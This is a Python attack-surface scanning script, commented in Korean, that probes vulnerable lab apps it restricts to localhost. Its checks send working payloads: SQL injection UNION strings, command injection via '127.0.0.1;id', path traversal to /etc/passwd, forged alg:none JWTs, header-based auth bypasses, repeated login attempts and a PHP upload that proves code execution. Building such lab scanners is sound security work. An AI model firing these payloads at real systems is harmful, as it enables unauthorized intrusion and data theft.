#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ASM(공격 표면 관리) 스캐닝 파이프라인 — 로컬 격리 랩 전용
==========================================================
대상(전부 내가 구축한 로컬 격리 타깃. --only 로 일부만 점검):
  - localhost:8083  NEXUS 통합계정   → Credential Stuffing + API 인증우회
  - localhost:8084  ShareHub (PHP)   → 파일업로드 웹셸(PHP2Shell) + OS 명령어 주입
  - localhost:8085  DevTools (Node)  → OS 명령어 주입 RCE (child_process)
외부 도메인/공인 IP/제3자 시스템은 절대 스캔하지 않는다(코드가 강제 차단).

공격자 관점(outside-in) 5단계, 타깃 유형별 점검 프로파일로 모듈화:
  1) Discovery    포트 스캔 + HTTP 상태·제목·헤더
  2) Fingerprint  기술스택 추정 + 노출 경로/숨김파일 + 엔드포인트 열거
  3) Assessment   공통 점검 + 유형별 점검(web_auth / php_rce / node_rce)
  4) Inventory    구조화 JSON {host,port,service,version,url,tech,findings[],severity}
  5) Diff         이전 baseline 과 비교해 신규 포트/엔드포인트/취약점만 추출

사용법:
  python main.py                 # 전체 타깃, Tier A(순수 Python)
  python main.py --only 8080     # ACME 단독(리포트/검증표의 18건 재현)
  python main.py --nuclei        # nuclei(Docker) 템플릿 점검 추가 (이미지 없으면 안내만)
  python main.py --nuclei --allow-pull
"""
import socket, json, sys, os, re, subprocess, argparse, datetime, glob, secrets

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

# ───────────────────────────────────────────────────────────────────────────
# 설정 — 랩 타깃. 기본은 전체. --only 로 일부만 점검.
#   (예: `python main.py --only 8080`  → ACME 단독 점검, 리포트/검증표의 18건 재현)
# ───────────────────────────────────────────────────────────────────────────
TARGETS = [
    {"host": "localhost", "port": 8080, "name": "ACME",      "type": "web_auth"},        # 인증·인가 우회 + 스터핑 + IDOR + SQLi
    {"host": "localhost", "port": 8081, "name": "OpenBoard", "type": "web_inject"},      # SQLi + Path Traversal (Stored XSS는 비파괴상 수동전용)
    {"host": "localhost", "port": 8083, "name": "NEXUS",     "type": "web_auth_nexus"},  # 스터핑 + API 인증우회
    {"host": "localhost", "port": 8084, "name": "ShareHub",  "type": "php_rce"},         # 파일업로드 웹셸 + 명령주입
    {"host": "localhost", "port": 8085, "name": "DevTools",  "type": "node_rce"},        # Node 명령주입 RCE (child_process)
]
HTTP_TIMEOUT = 5
OUT_DIR = os.path.dirname(os.path.abspath(__file__))
LOCAL_WHITELIST = {"localhost", "127.0.0.1", "::1", "0.0.0.0"}

try:
    import requests
except ImportError:
    print("[!] requests 모듈이 필요합니다:  python -m pip install requests")
    sys.exit(1)


# ───────────────────────────────────────────────────────────────────────────
# 0. GUARD — 대상이 로컬인지 재검증 (능동 스캔 전 필수). 외부면 거부.
# ───────────────────────────────────────────────────────────────────────────
def assert_local(host):
    h = host.strip().lower()
    if h not in LOCAL_WHITELIST:
        print("\n[거부] 대상이 로컬 화이트리스트에 없습니다: %r" % host)
        print("       허용되는 값: %s" % ", ".join(sorted(LOCAL_WHITELIST)))
        print("       외부 도메인/공인 IP 는 이 도구로 스캔할 수 없습니다.")
        sys.exit(2)
    return h

def conn_host(host):
    """Windows 에서 localhost 가 IPv6(::1)로 먼저 해석되면 Docker(IPv4) 연결이
    매 요청마다 지연된다. IPv4(127.0.0.1)로 고정해 회피."""
    return "127.0.0.1" if host.strip().lower() == "localhost" else host


# ───────────────────────────────────────────────────────────────────────────
# 1. DISCOVERY
# ───────────────────────────────────────────────────────────────────────────
def scan_port(host, port):
    assert_local(host)
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.settimeout(1.5)
    try:
        return s.connect_ex((conn_host(host), port)) == 0
    finally:
        s.close()

def http_probe(host, port):
    assert_local(host)
    url = "http://%s:%d/" % (conn_host(host), port)
    try:
        r = requests.get(url, timeout=HTTP_TIMEOUT, allow_redirects=True)
    except Exception as e:
        return {"url": url, "error": str(e)}
    title = ""
    m = re.search(r"<title>(.*?)</title>", r.text, re.I | re.S)
    if m: title = m.group(1).strip()[:120]
    return {"url": url, "status": r.status_code, "title": title,
            "server": r.headers.get("Server", ""), "x_powered_by": r.headers.get("X-Powered-By", ""),
            "set_cookie": r.headers.get("Set-Cookie", ""), "headers": dict(r.headers)}

def discovery(t):
    host, port = t["host"], t["port"]
    is_open = scan_port(host, port)
    print("   - %s:%d (%s)  %s" % (host, port, t["name"], "OPEN" if is_open else "closed"))
    if not is_open:
        return None
    probe = http_probe(host, port)
    return {"host": host, "port": port, "name": t["name"], "type": t["type"],
            "service": "http" if "status" in probe else "unknown",
            "url": probe.get("url"), "http": probe,
            "version": "", "tech": [], "findings": [], "severity": "info"}


# ───────────────────────────────────────────────────────────────────────────
# 2. FINGERPRINT
# ───────────────────────────────────────────────────────────────────────────
EXPOSED_PATHS = ["/.git/config", "/.env", "/config.json", "/backup.sql", "/.DS_Store",
                 "/web.config", "/backup/", "/admin", "/robots.txt", "/static/app.js"]
# 타깃 유형별로 열거해볼 엔드포인트
ENDPOINTS = {
    "web_auth":   ["/api/health", "/api/login", "/api/account/1", "/api/admin/users", "/api/me",
                   "/login", "/employees", "/api/employees", "/payroll", "/api/payroll/1"],
    "web_inject": ["/", "/search", "/download", "/api/health"],
    "web_auth_nexus": ["/api/health", "/api/login", "/api/account/1", "/api/admin/accounts", "/api/me", "/login"],
    "php_rce":    ["/", "/upload.php", "/tools.php", "/uploads/"],
    "node_rce":   ["/", "/api/health", "/api/ping", "/api/dns"],
}

def fingerprint(a):
    base = a["url"].rstrip("/")
    srv = (a["http"].get("server", "") + " " + a["http"].get("x_powered_by", "")).lower()
    tech = []
    if "werkzeug" in srv or "flask" in srv: tech.append("Flask/Werkzeug")
    if "apache" in srv: tech.append("Apache")
    if "php" in srv or "/php/" in base: tech.append("PHP")
    if "express" in srv: tech.append("Express")
    if a["type"] == "php_rce" and "PHP" not in tech: tech.append("PHP")
    if a["type"] == "node_rce" and "Express" not in tech: tech.append("Node.js/Express")
    a["tech"] = tech or ["unknown"]
    mv = re.search(r"(werkzeug|apache|php|nginx)[/ ]([0-9][0-9.]*)", srv)
    a["version"] = ("%s %s" % (mv.group(1), mv.group(2))) if mv else ""

    exposed, eps = [], []
    for p in EXPOSED_PATHS:
        try:
            r = requests.get(base + p, timeout=HTTP_TIMEOUT, allow_redirects=False)
            if r.status_code < 400 or r.status_code in (401, 403):
                exposed.append({"path": p, "status": r.status_code, "len": len(r.content)})
        except Exception: pass
    for p in ENDPOINTS.get(a["type"], []):
        try:
            eps.append({"path": p, "status": requests.get(base + p, timeout=HTTP_TIMEOUT).status_code})
        except Exception: pass
    a["exposed_paths"] = exposed
    a["api_endpoints"] = eps
    print("   - [%s] tech=%s version=%s · 노출경로 %d · 엔드포인트 %d"
          % (a["name"], a["tech"], a["version"] or "?", len(exposed), len(eps)))
    return a


# ───────────────────────────────────────────────────────────────────────────
# 3. ASSESSMENT — 공통 + 유형별
# ───────────────────────────────────────────────────────────────────────────
def add(a, fid, title, sev, ev):
    a["findings"].append({"id": fid, "title": title, "severity": sev, "evidence": ev})

def common_checks(a):
    """모든 HTTP 타깃 공통: 보안헤더 / CORS / 쿠키 / 민감파일 / 디렉터리 리스팅."""
    base = a["url"].rstrip("/"); h = a["http"].get("headers", {})
    miss = [x for x in ["Strict-Transport-Security", "Content-Security-Policy",
                        "X-Frame-Options", "X-Content-Type-Options"] if x not in h]
    if miss:
        add(a, "MISSING-HEADERS", "보안 헤더 누락: " + ", ".join(miss), "low", "root 응답")
    try:
        r = requests.get(base + "/", headers={"Origin": "https://evil.example"}, timeout=HTTP_TIMEOUT)
        if r.headers.get("Access-Control-Allow-Origin") == "https://evil.example":
            add(a, "CORS-REFLECT", "CORS Origin 반사(임의 출처 허용)", "medium", "ACAO 반사")
    except Exception: pass
    sc = a["http"].get("set_cookie", "")
    if sc and not all(f in sc for f in ["Secure", "HttpOnly"]):
        add(a, "COOKIE-FLAGS", "쿠키 보안 속성 누락(Secure/HttpOnly/SameSite)", "low", sc[:80])
    for p in ["/.env", "/.git/config", "/config.json", "/backup.sql"]:
        try:
            r = requests.get(base + p, timeout=HTTP_TIMEOUT)
            if r.status_code == 200 and r.content:
                add(a, "SENSITIVE-FILE", "민감 파일 노출: %s" % p, "high", "%s → 200 (%dB)" % (p, len(r.content)))
        except Exception: pass

def check_web_auth(a):
    """ACME(8080): Credential Stuffing + API 인증·인가 우회 + IDOR + SQLi."""
    base = a["url"].rstrip("/")
    # 계정 열거 + 속도제한 부재(스터핑)
    try:
        r_no = requests.post(base + "/api/login", json={"username": "____nouser____", "password": "x"}, timeout=HTTP_TIMEOUT)
        r_bad = requests.post(base + "/api/login", json={"username": "admin", "password": "x"}, timeout=HTTP_TIMEOUT)
        if r_no.text != r_bad.text:
            add(a, "USER-ENUM", "계정 열거: 응답 차이로 계정 존재 여부 노출", "medium", "no-user≠bad-pw")
        codes = [requests.post(base + "/api/login", json={"username": "admin", "password": "x%d" % i},
                               timeout=HTTP_TIMEOUT).status_code for i in range(8)]
        if codes.count(429) == 0 and codes.count(401) >= 6:
            add(a, "NO-RATELIMIT", "로그인 속도제한/계정잠금 부재 → Credential Stuffing 가능", "high",
                "8회 연속 실패 모두 401(429/잠금 없음)")
    except Exception: pass
    # 인증우회: 백도어 헤더(X-Debug-Auth) / 무효 Bearer
    try:
        if requests.get(base + "/api/account/1", headers={"X-Debug-Auth": "1"}, timeout=HTTP_TIMEOUT).status_code == 200:
            add(a, "AUTHZ-BACKDOOR", "API 인증 백도어 헤더(X-Debug-Auth:1) 우회", "critical", "/api/account/1")
    except Exception: pass
    try:
        if requests.get(base + "/api/account/1", headers={"Authorization": "Bearer INVALID"}, timeout=HTTP_TIMEOUT).status_code == 200:
            add(a, "AUTH-BYPASS", "무효 Bearer 토큰 수락(토큰 유효성 미검증)", "critical", "/api/account/1")
    except Exception: pass
    # 인가우회: 권한 헤더 조작(X-User-Role:admin)으로 관리자 API → 평문 비번 유출
    try:
        r = requests.get(base + "/api/admin/users", headers={"X-User-Role": "admin"}, timeout=HTTP_TIMEOUT)
        if r.status_code == 200 and "password" in r.text:
            add(a, "AUTHZ-HEADER", "권한 헤더 조작(X-User-Role:admin)으로 관리자 API 접근(평문 비번 유출)", "critical", "/api/admin/users")
    except Exception: pass
    # JWT alg:none
    try:
        import base64 as b64
        hdr = b64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').rstrip(b"=").decode()
        pl = b64.urlsafe_b64encode(b'{"sub":"atk","role":"admin"}').rstrip(b"=").decode()
        r = requests.get(base + "/api/me", headers={"Authorization": "Bearer %s.%s." % (hdr, pl)}, timeout=HTTP_TIMEOUT)
        if r.status_code == 200 and "admin" in r.text:
            add(a, "JWT-ALG-NONE", "JWT alg:none 서명 우회(role 위조)", "critical", "/api/me")
    except Exception: pass
    # 인증 없는 민감 API
    for p in ["/api/users", "/api/config", "/api/debug"]:
        try:
            if requests.get(base + p, timeout=HTTP_TIMEOUT).status_code == 200:
                add(a, "UNAUTH-API", "인증 없는 민감 API 노출: %s" % p, "high", "%s → 200" % p)
        except Exception: pass
    # IDOR: 급여 id 변경으로 타 직원 조회(백도어 헤더로 인증우회 후)
    try:
        r1 = requests.get(base + "/api/payroll/1", headers={"X-Debug-Auth": "1"}, timeout=HTTP_TIMEOUT)
        r2 = requests.get(base + "/api/payroll/2", headers={"X-Debug-Auth": "1"}, timeout=HTTP_TIMEOUT)
        if r1.status_code == 200 and r2.status_code == 200 and r1.text != r2.text:
            add(a, "IDOR", "IDOR: /api/payroll/<id> id 변경으로 타 직원 급여·계좌 열람", "high", "payroll/1≠payroll/2")
    except Exception: pass
    # SQLi: 직원검색 UNION 센티넬 추출(인증없는 /api/employees)
    try:
        sentinel = "ASMSQLI_SENTINEL"
        q = "zz%%' UNION SELECT 1,'%s','x','x','x','x','x','x','x','x'-- " % sentinel
        r = requests.get(base + "/api/employees", params={"q": q}, timeout=HTTP_TIMEOUT)
        if sentinel in r.text:
            add(a, "SQLI", "SQL Injection(UNION): /api/employees?q= 로 임의 데이터 추출", "critical",
                "UNION 센티넬 반환 확인")
    except Exception: pass

def check_php_rce(a):
    """ShareHub(8084): OS 명령어 주입 + 무검증 파일업로드 웹셸(PHP2Shell)."""
    base = a["url"].rstrip("/")
    # (1) OS 명령어 주입: host=127.0.0.1;id → uid= 출력되면 성공
    try:
        r = requests.get(base + "/tools.php", params={"host": "127.0.0.1;id"}, timeout=HTTP_TIMEOUT)
        if re.search(r"uid=\d+\(", r.text):
            add(a, "CMD-INJECTION", "OS 명령어 주입: /tools.php?host= (;id 실행)", "critical", "uid= 출력 확인")
    except Exception: pass
    # (2) 무검증 파일 업로드 → PHP 실행(RCE). 비파괴: system() 없이 마커만 echo 해 '실행 가능'만 증명.
    try:
        tok = "ASMRCE" + secrets.token_hex(4)
        fname = "asm_probe_%s.php" % secrets.token_hex(3)
        payload = "<?php echo '%s'; ?>" % tok           # 무해: 마커 출력만(명령 실행 안 함)
        requests.post(base + "/upload.php", files={"file": (fname, payload, "application/x-php")}, timeout=HTTP_TIMEOUT)
        r = requests.get(base + "/uploads/" + fname, timeout=HTTP_TIMEOUT)
        if tok in r.text:
            add(a, "UPLOAD-RCE", "무검증 파일 업로드 → PHP 웹셸 실행 가능(PHP2Shell)", "critical",
                "업로드한 .php 가 서버에서 실행됨(마커 반환): /uploads/%s" % fname)
    except Exception: pass

def check_web_inject(a):
    """OpenBoard(8081): SQL Injection + Path Traversal.
    (Stored XSS는 댓글 쓰기=비파괴 원칙 위반이라 자동 스캔 제외 → Burp 수동 점검 전용)"""
    base = a["url"].rstrip("/")
    # SQL Injection: 게시글 검색 UNION 센티넬 추출
    try:
        sentinel = "ASMSQLI_SENTINEL"
        q = "zz%%' UNION SELECT 1,'%s','x'-- " % sentinel
        r = requests.get(base + "/search", params={"q": q}, timeout=HTTP_TIMEOUT)
        if sentinel in r.text:
            add(a, "SQLI", "SQL Injection(UNION): /search?q= 로 임의 데이터 추출", "critical", "UNION 센티넬 반환 확인")
        elif re.search(r"(sql|syntax|sqlite|operationalerror)", r.text, re.I):
            add(a, "SQLI", "SQL Injection(오류 기반): /search?q= 에서 SQL 오류 노출", "high", "SQL 오류 메시지")
    except Exception: pass
    # Path Traversal: 파일 다운로드로 공개 경로 밖 파일 열람
    try:
        normal = requests.get(base + "/download", params={"file": "notice.txt"}, timeout=HTTP_TIMEOUT)
        trav = requests.get(base + "/download", params={"file": "../../../../etc/passwd"}, timeout=HTTP_TIMEOUT)
        if trav.status_code == 200 and "root:" in trav.text:
            add(a, "PATH-TRAVERSAL", "Path Traversal: /download?file=../ 로 시스템 파일(/etc/passwd) 열람", "high",
                "../../../../etc/passwd → root: 포함")
    except Exception: pass
    # Stored XSS 는 비파괴 원칙상 자동 미수행 — 수동(Burp) 전용임을 기록
    add(a, "XSS-MANUAL-NOTE", "Stored XSS(댓글)는 쓰기가 필요해 자동 스캔 제외 → Burp 수동 점검 대상", "info",
        "/post/<id>/comment (비파괴 원칙상 자동 미수행)")

def check_web_auth_nexus(a):
    """NEXUS(8083): Credential Stuffing + API 인증우회(ACME와 헤더/엔드포인트 명칭만 다름)."""
    base = a["url"].rstrip("/")
    # 계정 열거 + 속도제한 부재(스터핑)
    try:
        r_no = requests.post(base + "/api/login", json={"username": "____nouser____", "password": "x"}, timeout=HTTP_TIMEOUT)
        r_bad = requests.post(base + "/api/login", json={"username": "admin", "password": "x"}, timeout=HTTP_TIMEOUT)
        if r_no.text != r_bad.text:
            add(a, "USER-ENUM", "계정 열거: 응답 차이로 계정 존재 여부 노출", "medium", "no-user≠bad-pw")
        codes = [requests.post(base + "/api/login", json={"username": "admin", "password": "x%d" % i},
                               timeout=HTTP_TIMEOUT).status_code for i in range(8)]
        if codes.count(429) == 0 and codes.count(401) >= 6:
            add(a, "NO-RATELIMIT", "로그인 속도제한/계정잠금 부재 → Credential Stuffing 가능", "high",
                "8회 연속 실패 모두 401(429/잠금 없음)")
    except Exception: pass
    # 인증우회: 백도어 헤더 / 권한 헤더 / 무효 Bearer
    try:
        if requests.get(base + "/api/account/1", headers={"X-Internal-Auth": "1"}, timeout=HTTP_TIMEOUT).status_code == 200:
            add(a, "AUTHZ-BACKDOOR", "API 인증 백도어 헤더(X-Internal-Auth:1) 우회", "critical", "/api/account/1")
    except Exception: pass
    try:
        if requests.get(base + "/api/admin/accounts", headers={"X-Account-Tier": "staff"}, timeout=HTTP_TIMEOUT).status_code == 200:
            add(a, "AUTHZ-HEADER", "권한 헤더 조작(X-Account-Tier:staff)으로 관리자 API 접근", "critical", "/api/admin/accounts")
    except Exception: pass
    try:
        if requests.get(base + "/api/account/1", headers={"Authorization": "Bearer INVALID"}, timeout=HTTP_TIMEOUT).status_code == 200:
            add(a, "AUTH-BYPASS", "무효 Bearer 토큰 수락(토큰 유효성 미검증)", "critical", "/api/account/1")
    except Exception: pass
    # JWT alg:none
    try:
        import base64 as b64
        hdr = b64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').rstrip(b"=").decode()
        pl = b64.urlsafe_b64encode(b'{"sub":"atk","role":"staff"}').rstrip(b"=").decode()
        r = requests.get(base + "/api/me", headers={"Authorization": "Bearer %s.%s." % (hdr, pl)}, timeout=HTTP_TIMEOUT)
        if r.status_code == 200 and "staff" in r.text:
            add(a, "JWT-ALG-NONE", "JWT alg:none 서명 우회(role 위조)", "critical", "/api/me")
    except Exception: pass
    # IDOR: id 변경으로 타 계정
    try:
        r1 = requests.get(base + "/api/account/1", headers={"X-Internal-Auth": "1"}, timeout=HTTP_TIMEOUT)
        r2 = requests.get(base + "/api/account/2", headers={"X-Internal-Auth": "1"}, timeout=HTTP_TIMEOUT)
        if r1.status_code == 200 and r2.status_code == 200 and r1.text != r2.text:
            add(a, "IDOR", "IDOR: /api/account/<id> id 변경으로 타 사용자 정보 열람", "high", "account/1≠account/2")
    except Exception: pass

def check_node_rce(a):
    """DevTools(8085): child_process 명령어 주입 RCE."""
    base = a["url"].rstrip("/")
    for ep, key in [("/api/ping", "host"), ("/api/dns", "domain")]:
        try:
            r = requests.get(base + ep, params={key: "127.0.0.1;id"}, timeout=HTTP_TIMEOUT)
            if re.search(r"uid=\d+\(", r.text):
                root = "uid=0(root)" in r.text
                add(a, "CMD-INJECTION", "Node 명령어 주입 RCE: %s?%s= (;id 실행%s)"
                    % (ep, key, ", root" if root else ""), "critical",
                    "uid= 출력%s" % (" (root)" if root else ""))
        except Exception: pass

CVE_TABLE = {"werkzeug 3": [{"id": "CWE-16", "note": "개발 서버(Werkzeug) 운영 노출 시 디버거/정보노출 위험"}]}

def assessment(a, use_nuclei=False, allow_pull=False):
    common_checks(a)
    for key, cves in CVE_TABLE.items():
        if a.get("version", "").lower().startswith(key):
            for c in cves: add(a, c["id"], "알려진 이슈: " + c["note"], "medium", a["version"])
    {"web_auth": check_web_auth, "web_inject": check_web_inject, "web_auth_nexus": check_web_auth_nexus,
     "php_rce": check_php_rce, "node_rce": check_node_rce}.get(a["type"], lambda x: None)(a)
    if use_nuclei:
        a["nuclei"] = run_nuclei(a["port"], allow_pull)
    order = {"critical": 4, "high": 3, "medium": 2, "low": 1, "info": 0}
    if a["findings"]:
        a["severity"] = max((f["severity"] for f in a["findings"]), key=lambda s: order.get(s, 0))
    print("   - [%s] findings %d건 (최고 심각도: %s)" % (a["name"], len(a["findings"]), a["severity"]))
    return a


def run_nuclei(port, allow_pull):
    img = "projectdiscovery/nuclei:latest"
    if subprocess.run(["docker", "--version"], capture_output=True).returncode != 0:
        print("   - [nuclei] Docker 없음, 건너뜀"); return {"skipped": "no docker"}
    have = subprocess.run(["docker", "image", "inspect", img], capture_output=True).returncode == 0
    if not have:
        if not allow_pull:
            print("   - [nuclei] 이미지가 없습니다. 먼저 받으세요(전역 설치 아님):")
            print("       docker pull %s" % img)
            print("     또는  python main.py --nuclei --allow-pull")
            return {"skipped": "image not present", "pull_cmd": "docker pull %s" % img}
        print("   - [nuclei] pull 중…"); subprocess.run(["docker", "pull", img])
    target = "http://host.docker.internal:%d" % port
    print("   - [nuclei] 실행: %s (severity medium+)" % target)
    cmd = ["docker", "run", "--rm", "--add-host=host.docker.internal:host-gateway", img,
           "-u", target, "-severity", "medium,high,critical", "-jsonl", "-silent", "-duc"]
    try:
        out = subprocess.run(cmd, capture_output=True, text=True, timeout=600).stdout
    except Exception as e:
        return {"error": str(e)}
    res = []
    for line in out.splitlines():
        line = line.strip()
        if not line: continue
        try:
            j = json.loads(line)
            res.append({"template": j.get("template-id"), "severity": j.get("info", {}).get("severity"),
                        "name": j.get("info", {}).get("name"), "matched": j.get("matched-at")})
        except Exception: pass
    print("   - [nuclei] %d건" % len(res))
    return {"count": len(res), "results": res}


# ───────────────────────────────────────────────────────────────────────────
# 4. INVENTORY
# ───────────────────────────────────────────────────────────────────────────
def build_inventory(assets):
    return {
        "scan_time": datetime.datetime.now().isoformat(timespec="seconds"),
        "targets": [{"port": t["port"], "name": t["name"], "type": t["type"]} for t in TARGETS],
        "assets": [{
            "host": a["host"], "port": a["port"], "name": a["name"], "type": a["type"],
            "service": a["service"], "version": a.get("version", ""), "url": a.get("url", ""),
            "tech": a.get("tech", []), "severity": a.get("severity", "info"),
            "exposed_paths": a.get("exposed_paths", []), "api_endpoints": a.get("api_endpoints", []),
            "findings": a.get("findings", []), "nuclei": a.get("nuclei"),
        } for a in assets],
    }


# ───────────────────────────────────────────────────────────────────────────
# 5. DIFF
# ───────────────────────────────────────────────────────────────────────────
def latest_previous(out_dir, current_path):
    files = sorted(glob.glob(os.path.join(out_dir, "asm_result_*.json")))
    files = [f for f in files if os.path.abspath(f) != os.path.abspath(current_path)]
    return files[-1] if files else None

def load_previous(out_dir, out_path):
    if os.path.exists(out_path):
        return out_path, json.load(open(out_path, encoding="utf-8"))
    p = latest_previous(out_dir, out_path)
    return (p, json.load(open(p, encoding="utf-8"))) if p else (None, None)

def diff(inv, prev_path, prev):
    if not prev:
        print("   - 이전 결과 없음 → baseline 저장")
        return {"baseline": True, "new_ports": [], "new_endpoints": [], "new_findings": []}
    def ports(x): return {a["port"] for a in x["assets"]}
    def eps(x): return {(a["port"], e["path"]) for a in x["assets"] for e in a.get("api_endpoints", [])}
    def finds(x): return {(a["port"], f["id"]) for a in x["assets"] for f in a.get("findings", [])}
    d = {"baseline": False, "compared_to": os.path.basename(prev_path),
         "new_ports": sorted(ports(inv) - ports(prev)),
         "new_endpoints": sorted(list(eps(inv) - eps(prev))),
         "new_findings": sorted(list(finds(inv) - finds(prev)))}
    print("   - 신규 포트 %d · 엔드포인트 %d · 취약점 %d"
          % (len(d["new_ports"]), len(d["new_endpoints"]), len(d["new_findings"])))
    return d


# ───────────────────────────────────────────────────────────────────────────
# 출력
# ───────────────────────────────────────────────────────────────────────────
def print_summary(inv, diff_res):
    order = {"critical": 4, "high": 3, "medium": 2, "low": 1, "info": 0}
    rows = []
    for a in inv["assets"]:
        for f in a["findings"]:
            rows.append((f["severity"], a["port"], a["name"], f["id"], f["title"]))
    rows.sort(key=lambda r: order.get(r[0], 0), reverse=True)
    names = "/".join(a["name"] for a in inv["assets"]) or "-"
    print("\n" + "=" * 80)
    print(" ASM 요약  —  대상: %s  (%s)" % (names, inv["scan_time"]))
    print("=" * 80)
    counts = {}
    for s, *_ in rows: counts[s] = counts.get(s, 0) + 1
    print(" 총 findings: %d   " % len(rows) +
          "  ".join("%s=%d" % (k, counts.get(k, 0)) for k in ["critical", "high", "medium", "low"]))
    print("-" * 80)
    print(" %-9s %-6s %-10s %-16s %s" % ("심각도", "포트", "타깃", "ID", "취약점"))
    print("-" * 80)
    for s, port, name, fid, title in rows:
        print(" %-9s %-6s %-10s %-16s %s" % (s.upper(), port, name, fid, title[:34]))
    if not diff_res.get("baseline"):
        print("-" * 80); print(" [변화] 신규 취약점:", diff_res["new_findings"] or "없음")
    print("=" * 80)


def main():
    ap = argparse.ArgumentParser(description="로컬 ASM 파이프라인(8083/8084/8085 전용)")
    ap.add_argument("--only", help="특정 포트만(쉼표구분). 예: --only 8084,8085")
    ap.add_argument("--nuclei", action="store_true", help="nuclei(Docker) 템플릿 점검 추가")
    ap.add_argument("--allow-pull", action="store_true", help="nuclei 이미지 없으면 pull 허용")
    args = ap.parse_args()

    targets = TARGETS
    if args.only:
        want = {int(p) for p in args.only.split(",") if p.strip()}
        targets = [t for t in TARGETS if t["port"] in want]
    for t in targets:
        assert_local(t["host"])              # ★ 로컬 검증
    print("점검 대상: " + ", ".join("%s(%d/%s)" % (t["name"], t["port"], t["type"]) for t in targets) + "\n")

    print("[1/5] Discovery — 포트 스캔 + HTTP 프로브")
    assets = [a for a in (discovery(t) for t in targets) if a and a["service"] == "http"]

    print("[2/5] Fingerprint — 기술스택 + 노출경로 + 엔드포인트 열거")
    for a in assets: fingerprint(a)

    print("[3/5] Assessment — 공통 + 유형별(web_auth 인증·인가우회/스터핑 · web_inject SQLi·Path Traversal · php_rce 웹셸·명령주입)")
    for a in assets: assessment(a, use_nuclei=args.nuclei, allow_pull=args.allow_pull)

    print("[4/5] Inventory — 구조화 JSON 생성")
    inv = build_inventory(assets)

    print("[5/5] Diff — 이전 baseline 과 비교")
    out_path = os.path.join(OUT_DIR, "asm_result_%s.json" % datetime.date.today().strftime("%Y%m%d"))
    prev_path, prev_inv = load_previous(OUT_DIR, out_path)
    inv["diff"] = diff(inv, prev_path, prev_inv)
    json.dump(inv, open(out_path, "w", encoding="utf-8"), ensure_ascii=False, indent=2)
    print("\n저장: %s" % out_path)
    print_summary(inv, inv["diff"])


if __name__ == "__main__":
    main()
